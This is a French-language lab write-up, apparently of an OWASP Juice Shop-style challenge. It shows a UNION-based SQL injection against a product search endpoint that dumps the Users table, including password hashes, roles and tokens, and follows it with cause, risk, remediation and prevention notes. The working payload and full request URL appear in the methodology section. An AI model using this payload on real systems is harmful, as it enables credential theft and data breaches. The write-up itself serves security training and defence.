# User Credentials

- **Catégorie** : Injection
- **Difficulté** : 4
- **Tags** : SQL Injection, UNION-based, Data Exfiltration, Credentials Theft

## Méthodologie

1. Utilisation de l'injection SQL identifiée
   - Base : Même technique que pour extraire le schéma de la DB
   - Endpoint : `/rest/products/search?q=`

2. Construction de la requête d'extraction
   - Technique : UNION-based SQL Injection
   - Objectif : Extraire les données de la table Users

3. Sélection des colonnes sensibles
   - Colonnes ciblées : `id, username, email, password, role, deluxeToken, deletedAt, isActive, createdAt`(récupéré grace à la db)
   - Payload :
   ```
   banana'))UNION SELECT id,username,email,password,role,deluxeToken,deletedAt,isActive,createdAt FROM Users--
   ```
   - URL complète :
   ```
   GET /rest/products/search?q=banana'))UNION%20SELECT%20id,username,email,password,role,deluxeToken,deletedAt,isActive,createdAt%20FROM%20Users--
   ```

4. Résultat
   - Exfiltration de TOUS les credentials utilisateurs
   - Données obtenues : emails, hashs de mots de passe, rôles, tokens, etc.

## Vulnérabilité

- **Type** : SQL Injection (UNION-based) - Data Exfiltration
- **Composant affecté** : API - Endpoint de recherche de produits
- **Sévérité** : Critique
- **Cause** : 
  - Absence de requêtes préparées
  - Concaténation directe de l'input dans la requête SQL
  - Pas de limitation sur les tables accessibles

## Risques

- **Exfiltration MASSIVE de credentials**
- Exposition de tous les hashs de mots de passe
- Révélation des emails de tous les utilisateurs
- Exposition des rôles (identification des admins)
- Cracking des hashs MD5 (si utilisé)
- Impact métier : Violation de données catastrophique, class-action, faillite de confiance

## Actions

- **Correction** : 
  - **CRITIQUE** : Utiliser exclusivement des Prepared Statements
  - Implémenter un ORM (Object-Relational Mapping) sécurisé
  - Ne JAMAIS concaténer l'input dans SQL
  - Principe du moindre privilège pour le compte DB (pas de SELECT sur Users depuis l'app publique)
  - Migrer vers un hashing moderne (bcrypt)
  - Invalider tous les tokens existants
  - Forcer un reset de tous les mots de passe
  
- **Prévention** : 
  - Segmentation de la base de données (lecture seule pour certaines tables)
  - WAF (Web Application Firewall) avec protection SQL injection
  - SAST (Static Application Security Testing) /DAST (Dynamic Application Security Testing) automatisés
  - Monitoring des requêtes anormales
  - Alertes sur les accès à la table Users
  - Encryption des données sensibles au repos
  - Audits de sécurité réguliers
  - Formation obligatoire OWASP Top 10
  - Notification obligatoire CNIL (Commission Nationale de l’Informatique et des Libertés)/
       RGPD en cas de breach (Règlement Général sur la Protection des Données)

## Conclusion

- Compétences acquises : Exploitation de SQL Injection UNION-based pour l'exfiltration complète de credentials utilisateurs, démontrant la criticité absolue des requêtes préparées et du principe du moindre privilège.